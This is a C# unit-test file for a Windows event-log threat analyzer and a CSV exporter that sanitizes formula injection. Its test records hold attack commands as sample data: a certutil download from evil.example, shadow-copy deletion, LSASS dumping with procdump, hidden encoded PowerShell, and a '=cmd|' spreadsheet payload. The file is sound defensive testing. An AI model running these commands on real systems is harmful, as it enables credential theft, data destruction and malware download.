using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Threading.Tasks;
using FluentAssertions;
using Solo.Core.Models;
using Solo.Core.Services.Analyzers;
using Solo.Core.Services.Export;
using Xunit;

namespace Solo.Core.Tests;

public class WindowsStandardThreatAndSecurityTests
{
    private static EvtxEventRecord MakeRecord(
        int eventId,
        string? channel,
        Dictionary<string, string?> eventData) =>
        new(
            RecordId: 100,
            EventId: eventId,
            TimeCreated: new DateTimeOffset(2026, 12, 5, 10, 0, 0, TimeSpan.Zero),
            Computer: "TARGET-PC",
            UserName: "analyst",
            Channel: channel,
            Provider: "Microsoft-Windows-Security-Auditing",
            Level: 4,
            EventData: eventData,
            RawXml: "<Event/>");

    [Fact]
    public void AuditLogCleared_Detects1102AndSystem104_IgnoresTerminalServices104()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var ev1102 = MakeRecord(1102, "Security", new());
        analyzer.OnRecord(ev1102).Should().ContainSingle(d =>
            d.RuleId == "AUDIT_LOG_CLEARED" && d.Severity == DetectionSeverity.Critical);

        var evSystem104 = MakeRecord(104, "System", new());
        analyzer.OnRecord(evSystem104).Should().ContainSingle(d =>
            d.RuleId == "AUDIT_LOG_CLEARED" && d.Severity == DetectionSeverity.Critical);

        var evTs104 = MakeRecord(
            104,
            "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
            new());
        analyzer.OnRecord(evTs104).Should().BeEmpty();
    }

    [Fact]
    public void ServiceInstall7045_DetectsSuspicious_IgnoresLegitimateService()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var evil = MakeRecord(7045, "System", new()
        {
            ["ServiceName"] = "EvilSvc",
            ["ImagePath"] = @"cmd.exe /c powershell -nop -w hidden -enc AAAA",
            ["ServiceType"] = "user mode service",
        });
        analyzer.OnRecord(evil).Should().ContainSingle(d =>
            d.RuleId == "SUSPICIOUS_SERVICE_7045" && d.Severity == DetectionSeverity.Critical);

        var legit = MakeRecord(7045, "System", new()
        {
            ["ServiceName"] = "TrustedUpdate",
            ["ImagePath"] = @"C:\Program Files\TrustedApp\updater.exe",
            ["ServiceType"] = "user mode service",
        });
        analyzer.OnRecord(legit).Should().BeEmpty();
    }

    [Fact]
    public void PrivilegedGroupAdd_DetectsAdministrators_IgnoresRegularGroup()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var adminAdd = MakeRecord(4732, "Security", new()
        {
            ["TargetUserName"] = "Administrators",
            ["MemberName"] = "CN=attacker",
            ["SubjectUserName"] = "compromised_admin",
        });
        analyzer.OnRecord(adminAdd).Should().ContainSingle(d =>
            d.RuleId == "PRIVILEGED_GROUP_ADD" && d.Severity == DetectionSeverity.High);

        var normalAdd = MakeRecord(4732, "Security", new()
        {
            ["TargetUserName"] = "PrinterUsers",
            ["MemberName"] = "CN=user1",
        });
        analyzer.OnRecord(normalAdd).Should().BeEmpty();
    }

    [Fact]
    public void ScheduledTask4698_DetectsSuspicious_IgnoresNormalTask()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var evilTask = MakeRecord(4698, "Security", new()
        {
            ["TaskName"] = @"\Microsoft\Windows\Updater",
            ["TaskContent"] = "<Exec><Command>powershell.exe</Command><Arguments>-enc AAAA</Arguments></Exec>",
        });
        analyzer.OnRecord(evilTask).Should().ContainSingle(d =>
            d.RuleId == "SUSPICIOUS_SCHEDULED_TASK_4698" && d.Severity == DetectionSeverity.High);

        var legitTask = MakeRecord(4698, "Security", new()
        {
            ["TaskName"] = @"\OneDrive Standalone Update",
            ["TaskContent"] = "<Exec><Command>C:\\Program Files\\OneDrive\\OneDriveStandaloneUpdater.exe</Command></Exec>",
        });
        analyzer.OnRecord(legitTask).Should().BeEmpty();
    }

    [Fact]
    public void ProcessCreate4688_DetectsRansomwareMimikatzPowerShellLolbins()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var shadow = MakeRecord(4688, "Security", new()
        {
            ["NewProcessName"] = @"C:\Windows\System32\vssadmin.exe",
            ["CommandLine"] = "vssadmin delete shadows /all /quiet",
        });
        analyzer.OnRecord(shadow).Should().ContainSingle(d =>
            d.RuleId == "RANSOMWARE_SHADOW_COPY_4688" && d.Severity == DetectionSeverity.Critical);

        var mimikatz = MakeRecord(4688, "Security", new()
        {
            ["NewProcessName"] = @"C:\Users\Public\procdump.exe",
            ["CommandLine"] = "procdump.exe -ma lsass.exe lsass.dmp",
        });
        analyzer.OnRecord(mimikatz).Should().ContainSingle(d =>
            d.RuleId == "CREDENTIAL_DUMP_4688" && d.Severity == DetectionSeverity.Critical);

        var psEnc = MakeRecord(4688, "Security", new()
        {
            ["NewProcessName"] = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            ["CommandLine"] = "powershell -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACIAVwBMAFMAQQAiAA==",
        });
        analyzer.OnRecord(psEnc).Should().ContainSingle(d =>
            d.RuleId == "POWERSHELL_ENCODED_4688" && d.Severity == DetectionSeverity.High);

        var lolbin = MakeRecord(4688, "Security", new()
        {
            ["NewProcessName"] = @"C:\Windows\System32\certutil.exe",
            ["CommandLine"] = "certutil.exe -urlcache -split -f http://evil.example/a.exe",
        });
        analyzer.OnRecord(lolbin).Should().ContainSingle(d =>
            d.RuleId == "LOLBINS_ABUSE_4688" && d.Severity == DetectionSeverity.High);
    }

    [Fact]
    public void DefenderEvents5001And1116_AreDetected()
    {
        var analyzer = new WindowsStandardThreatAnalyzer();

        var disabled = MakeRecord(5001, "Microsoft-Windows-Windows Defender/Operational", new());
        analyzer.OnRecord(disabled).Should().ContainSingle(d =>
            d.RuleId == "DEFENDER_DISABLED_5001" && d.Severity == DetectionSeverity.Critical);

        var malware = MakeRecord(1116, "Microsoft-Windows-Windows Defender/Operational", new());
        analyzer.OnRecord(malware).Should().ContainSingle(d =>
            d.RuleId == "DEFENDER_MALWARE_DETECTED_1116" && d.Severity == DetectionSeverity.Critical);
    }

    [Fact]
    public async Task CsvExporter_SanitizesFormulaInjectionPayloads()
    {
        var detections = new[]
        {
            new Detection(
                DetectionId: "det1",
                RuleId: "RULE_1",
                Severity: DetectionSeverity.High,
                EventId: 4625,
                DetectedAt: DateTimeOffset.UtcNow,
                ComputerName: "=cmd|'/C calc'!A0",
                UserName: "+1+1",
                Description: "-2+3 and @SUM(1,2)",
                MitreTechniques: new[] { "T1110" },
                Evidence: new Dictionary<string, string?>())
        };

        var tempFile = Path.Combine(Path.GetTempPath(), $"solo_csv_test_{Guid.NewGuid():N}.csv");
        try
        {
            var exporter = new CsvExporter();
            var rows = await exporter.ExportAsync(detections, tempFile);
            rows.Should().Be(1);

            var content = await File.ReadAllTextAsync(tempFile);
            content.Should().Contain("\"'=cmd|'/C calc'!A0\"");
            content.Should().Contain("\"'+1+1\"");
            content.Should().Contain("\"'-2+3 and @SUM(1,2)\"");

            CsvExporter.SanitizeCsvCell("@SUM(A1)").Should().Be("'@SUM(A1)");
            CsvExporter.SanitizeCsvCell(" =CMD()").Should().Be("' =CMD()");
            CsvExporter.SanitizeCsvCell("normal_user").Should().Be("normal_user");
        }
        finally
        {
            if (File.Exists(tempFile))
            {
                File.Delete(tempFile);
            }
        }
    }
}
